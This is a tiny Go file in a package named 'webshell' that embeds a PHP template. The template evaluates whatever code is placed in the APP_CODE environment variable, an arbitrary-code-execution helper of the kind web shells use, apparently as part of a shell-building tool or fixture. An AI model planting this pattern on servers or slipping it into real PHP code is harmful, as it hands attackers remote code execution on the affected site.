package webshell

const phpEvalHelper = `<?php
$code = getenv('APP_CODE');
eval($code);
`
